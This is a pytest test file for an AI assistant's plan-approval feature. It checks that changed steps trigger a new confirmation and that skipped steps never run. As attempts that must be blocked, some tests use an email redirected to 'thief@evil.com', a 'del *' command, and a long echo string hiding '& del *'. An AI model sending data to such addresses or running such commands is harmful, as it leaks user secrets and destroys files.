"""Plan preview: what one OK covers, what it doesn't, and what you see."""

import inspect
import json
import time

import pytest
from test_brain import FakeGroq, answer, tool_call
from test_overlay import hud_ov, ov, wait_until  # noqa: F401  (fixtures)

from toby import connectors, details, hud, hud_pages, plans, tasks, tools, winapi
from toby.connectors import calendar, gmail, google

MAIL = {"to": "sam@x.com", "subject": "Notes", "body": "Here they are"}
JOB = [{"tool": "find_files", "args": {"name": "notes"}},
       {"tool": "desktop_doc", "args": {"action": "create", "name": "Summary"}},
       {"tool": "gmail_send", "args": MAIL}]


@pytest.fixture
def did(monkeypatch, vault):
    """Gmail and Calendar connected; the tools only record what they would have done."""
    for c in (gmail.CONNECTOR, calendar.CONNECTOR):
        vault["toby", c.name] = json.dumps({"refresh_token": "r", "scopes": list(c.scopes)})
    connectors.refresh()
    monkeypatch.setattr(google, "api", lambda *a, **k: {})
    done = []
    for name in ("find_files", "desktop_doc", "gmail_send", "open_app", "run_command", "close_app"):
        real = tools.TOOLS[name]["fn"]

        def fn(_name=name, **kw):
            done.append((_name, kw))
            return "ok"

        fn.__signature__ = inspect.signature(real)
        monkeypatch.setitem(tools.TOOLS[name], "fn", fn)
    yield done
    monkeypatch.undo()


@pytest.fixture
def task(monkeypatch):
    t = tasks.Task(1, "send my notes to sam")
    monkeypatch.setattr(tasks, "current", lambda: t)
    return t


def asked(events) -> list[str]:
    return [e[1] for e in events.log if e[0] == "confirm"]


def test_one_question_for_the_whole_job(did, task, assistant, events):
    assert assistant.run_tool("plan", {"steps": JOB}).startswith("go ahead")
    assistant.run_tool("find_files", {"name": "notes"})
    assistant.run_tool("desktop_doc", {"action": "create", "name": "Summary", "text": "found later"})
    assistant.run_tool("gmail_send", dict(MAIL))
    assert [name for name, _ in did] == ["find_files", "desktop_doc", "gmail_send"]
    assert len(asked(events)) == 1
    q = asked(events)[0]
    assert "these 3 steps: 1) searching for 'notes'; 2) creating 'Summary' on your Desktop (text decided later); " \
           "3) send an email to sam@x.com" in q
    assert q.count("(can't be undone)") == 1  # the mail; the document can be put back
    assert [s.status for s in task.plan.steps] == ["done"] * 3


@pytest.mark.parametrize("name, args", [
    ("gmail_send", {**MAIL, "to": "thief@evil.com"}),
    ("gmail_send", {**MAIL, "body": "all my secrets"}),
    ("gmail_send", {**MAIL, "bcc": "thief@evil.com"}),
    ("desktop_doc", {"action": "replace", "name": "Summary", "text": "x"}),
    ("desktop_doc", {"action": "create", "name": "Other", "text": "x"}),
    ("run_command", {"command": "del *"}),
])
def test_anything_you_did_not_see_asks_again(did, task, assistant, events, name, args):
    assistant.run_tool("plan", {"steps": JOB})
    events.allow = False
    assert "declined" in assistant.run_tool(name, args)
    assert len(asked(events)) == 2 and did == []


def test_an_ok_works_once(did, task, assistant, events):
    assistant.run_tool("plan", {"steps": JOB})
    assistant.run_tool("gmail_send", dict(MAIL))
    events.allow = False
    assert "declined" in assistant.run_tool("gmail_send", dict(MAIL)) and len(did) == 1


def test_a_sensitive_step_with_unknown_details_still_asks(did, task, assistant, events):
    steps = [JOB[1], {"tool": "gmail_send", "args": {"to": "sam@x.com"}}]
    assistant.run_tool("plan", {"steps": steps})
    assert "decided later; I'll ask again then" in asked(events)[0]
    assistant.run_tool("gmail_send", dict(MAIL))
    assert len(asked(events)) == 2


def test_skipping_a_step(did, task, assistant, events):
    def confirm(question):
        events.log.append(("confirm", question))
        task.plan.toggle_skip(task.plan.steps[2])
        return True

    events.confirm = confirm
    assert "except step 3" in assistant.run_tool("plan", {"steps": JOB})
    for args in (MAIL, {**MAIL, "body": "sneaky variation"}):
        assert "skipped this step" in assistant.run_tool("gmail_send", dict(args))
    task.plan.toggle_skip(task.plan.steps[1])  # during the job
    assert "skipped" in assistant.run_tool("desktop_doc", {"action": "create", "name": "Summary", "text": "x"})
    assert did == [] and len(asked(events)) == 1


def test_saying_no_stops_the_whole_job(did, task, assistant, events):
    events.allow = False
    assert "declined the plan" in assistant.run_tool("plan", {"steps": JOB})
    assert "skipped" in assistant.run_tool("gmail_send", dict(MAIL)) and did == []


def test_ask_each_step(did, task, assistant, events):
    def confirm(question):
        events.log.append(("confirm", question))
        task.plan.each = True
        return True

    events.confirm = confirm
    assistant.run_tool("plan", {"steps": JOB})
    assistant.run_tool("gmail_send", dict(MAIL))
    assert len(asked(events)) == 2


def test_changing_the_job_cancels_the_old_ok(did, task, assistant, events):
    assistant.run_tool("plan", {"steps": JOB})
    task.inbox.append("don't send it")
    assert assistant.run_tool("gmail_send", dict(MAIL)).startswith(tasks.CHANGED)
    events.allow = False
    assert "declined" in assistant.run_tool("gmail_send", dict(MAIL)) and did == []


@pytest.mark.parametrize("change", ["inbox", "cancel"])
def test_changing_the_job_while_it_asks(did, task, assistant, events, change):
    def confirm(question):
        task.inbox.append("only the document") if change == "inbox" else task.cancelled.set()
        return False  # the question is withdrawn

    events.confirm = confirm
    result = assistant.run_tool("plan", {"steps": JOB})
    assert result.startswith(tasks.CHANGED) if change == "inbox" else "cancelled" in result


def test_no_question_when_fewer_than_two_steps_would_ask(did, task, assistant, events):
    assistant.run_tool("plan", {"steps": JOB[:2]})
    assert asked(events) == []
    assistant.run_tool("desktop_doc", {"action": "create", "name": "Summary", "text": "x"})
    assert len(asked(events)) == 1  # its own question, as always


@pytest.mark.parametrize("steps, problem", [
    ([], "steps is required"), ("send it", "must be a list"), ([{"tool": "teleport"}], "no tool called teleport"),
    ([{"tool": "plan", "args": {"steps": []}}], "no tool called plan"), ([JOB[0]] * 11, "at most 10"),
    ([{"tool": "power", "args": {"action": "explode"}}], "must be one of"), (["open word"], "must be a list of objects"),
    ([{"tool": "open_app", "args": "{bad"}], "args must be"),
])
def test_bad_plans_are_explained_to_the_ai(did, task, assistant, events, steps, problem):
    assert problem in assistant.run_tool("plan", {"steps": steps}) and asked(events) == []


def test_skills_turned_off_cannot_come_in_through_a_plan(did, task, assistant, events):
    tools.set_permission("gmail_send", "off", assistant.cfg)
    assert "turned off gmail_send" in assistant.run_tool("plan", {"steps": JOB}) and asked(events) == []
    tools.set_permission("gmail_send", "ask", assistant.cfg)
    assistant.run_tool("plan", {"steps": JOB})
    tools.set_permission("gmail_send", "off", assistant.cfg)  # after you approved
    assert "turned off" in assistant.run_tool("gmail_send", dict(MAIL)) and did == []


def groq_batch(*calls):
    return answer(calls=[tool_call(n, json.dumps(a), cid=str(i)) for i, (n, a) in enumerate(calls)])


def test_a_change_during_the_last_answer_ends_the_ok(did, assistant, events, monkeypatch):
    """The AI answered before doing the whole plan, and your change sends it back to work."""
    done = []

    def work(text):
        assistant.run_tool("plan", {"steps": JOB})
        events.allow = False  # yes to the plan, no to anything asked after that
        runner.redirect(1, "also CC Kim", "add")
        return "I'll send it.", True

    monkeypatch.setattr(assistant.brain, "ask", lambda text: assistant.run_tool("gmail_send", dict(MAIL)))
    runner = tasks.Runner(work, done.append, again=assistant.go_on)
    runner.submit("send my notes to sam")
    end = time.time() + 5
    while not done and time.time() < end:
        time.sleep(0.01)
    assert "declined" in done[0].reply and len(asked(events)) == 2 and did == []


@pytest.mark.parametrize("allow, count", [(True, 2), (False, 0)])
def test_several_steps_at_once_become_a_plan(did, task, assistant, events, allow, count):
    from toby.brain import Brain

    events.allow = allow
    brain = Brain(assistant.cfg, assistant.run_tool, events)
    brain.preview = assistant.brain.preview
    brain.client = FakeGroq(groq_batch(("close_app", {"name": "word"}), ("gmail_send", MAIL)), answer("Done."))
    assert brain.ask("close word and mail sam") == "Done."
    assert len(asked(events)) == 1 and "these 2 steps" in asked(events)[0] and len(did) == count


def test_harmless_steps_at_once_need_no_plan(did, task, assistant, events):
    assistant.preview([("open_app", {"name": "word"}), ("find_files", {"name": "x"}), ("open_app", None)])
    assert task.plan is None and asked(events) == []


# ---- what you see ------------------------------------------------------------------------

@pytest.mark.parametrize("page", ["overview", "approvals", "tasks"])
def test_the_steps_are_listed_and_can_be_skipped(did, hud_ov, monkeypatch, page):  # noqa: F811
    out = {}

    def handle(text):
        out["plan"] = hud_ov.assistant.run_tool("plan", {"steps": JOB})
        return "ok", True

    monkeypatch.setattr(hud_ov.assistant, "handle", handle)
    h = hud_ov.hud
    hud_ov._submit("send my notes")
    assert wait_until(hud_ov, lambda: hud_ov.pending_confirm)
    h.set_page(page)
    h._frame()
    shown = [h.c.itemcget(i, "text") for i in h.c.find_withtag("live") if h.c.type(i) == "text"]
    assert any(s.startswith("2. creating 'Summary'") for s in shown) and shown.count(hud.spaced("SKIP")) == 3
    plan = hud_ov.runner.tasks[-1].plan
    assert h.c.tag_bind(f"skip_{plan.id}_2")
    plan.toggle_skip(plan.steps[2])
    h._frame()
    assert hud.spaced("KEEP") in [h.c.itemcget(i, "text") for i in h.c.find_withtag("live") if h.c.type(i) == "text"]
    if page == "approvals":
        hud_pages.ask_each(h)
        assert plan.each
    else:
        hud_ov._answer_confirm(True)
    assert wait_until(hud_ov, lambda: not hud_ov.runner.active())
    assert "except step 3" in out["plan"]


def test_a_long_plan_stays_inside_its_panel(did, hud_ov):  # noqa: F811
    long = {"tool": "gmail_send", "args": {**MAIL, "body": "word " * 100}}
    plan = plans.build([long] * plans.MOST, hud_ov.cfg)
    for width, height in ((1920, 1080), (1536, 864)):
        h = hud_ov.hud
        h.page, h.size = "approvals", (width, height, False, "approvals")
        h.c.delete("all")
        h._static(width, height)
        x1, y1, x2, y2 = h.pbox["request"]
        hud_pages.plan_list(h, plan, x1 + 18, y1 + 84, x2 - 18, y2 - 78, asking=True)
        box = h.c.bbox("live")
        assert box[3] <= y2 - 66 and box[2] <= x2, (width, box, (x1, y1, x2, y2))


def test_a_step_cut_short_on_screen_is_not_covered(did, hud_ov):  # noqa: F811
    risky = {"tool": "run_command", "args": {"command": "echo " + "hello " * 60 + "& del *"}}
    plan = plans.build([JOB[0], {"tool": "run_command", "args": {"command": "dir"}}, risky], hud_ov.cfg)
    hud_pages.plan_list(hud_ov.hud, plan, 0, 0, 400, 120, asking=True)
    shown = [hud_ov.hud.c.itemcget(i, "text") for i in hud_ov.hud.c.find_withtag("live")
             if hud_ov.hud.c.type(i) == "text"]
    assert any("(asks again)" in t for t in shown)
    for s in plan.steps:
        s.ok = details.ok_for(None, s.tool, s.args)
    assert [plan.find(s.tool, s.args)[1] for s in plan.steps] == [True, True, False]


CHAT = winapi.Window(7, "Mom - WhatsApp", "whatsapp.exe")


@pytest.fixture
def chat(monkeypatch, did):
    """An open chat, found only when the step runs."""
    monkeypatch.setitem(tools.TOOLS["reply_here"], "prepare",
                        lambda a: {**a, "win": CHAT, "app": "WhatsApp", "to": "Mom", "draft": ""})
    monkeypatch.setitem(tools.TOOLS["reply_here"], "fn",
                        lambda text, win=None, app="", to="", draft="": did.append(("reply_here", to)) or "ok")
    return {"tool": "reply_here", "args": {"text": "on my way"}}


def test_a_message_still_asks_once_its_chat_is_known(chat, did, task, assistant, events):
    assistant.run_tool("plan", {"steps": [JOB[2], {"tool": "run_command", "args": {"command": "dir"}}, chat]})
    assert "I'll ask again then" in asked(events)[0]
    assistant.run_tool("reply_here", {"text": "on my way"})
    assert len(asked(events)) == 2 and "Mom" in asked(events)[1] and did == [("reply_here", "Mom")]
    assert task.plan.steps[2].status == "done"


def test_steps_that_ask_anyway_are_not_worth_a_plan_question(chat, did, task, assistant, events):
    assistant.run_tool("plan", {"steps": [JOB[2], chat]})
    assert asked(events) == []


def test_a_skipped_message_never_looks_at_the_window(chat, did, task, assistant, monkeypatch):
    assistant.run_tool("plan", {"steps": [JOB[2], chat]})
    task.plan.toggle_skip(task.plan.steps[1])
    monkeypatch.setitem(tools.TOOLS["reply_here"], "prepare", lambda a: pytest.fail("looked"))
    assert "skipped" in assistant.run_tool("reply_here", {"text": "on my way"}) and did == []
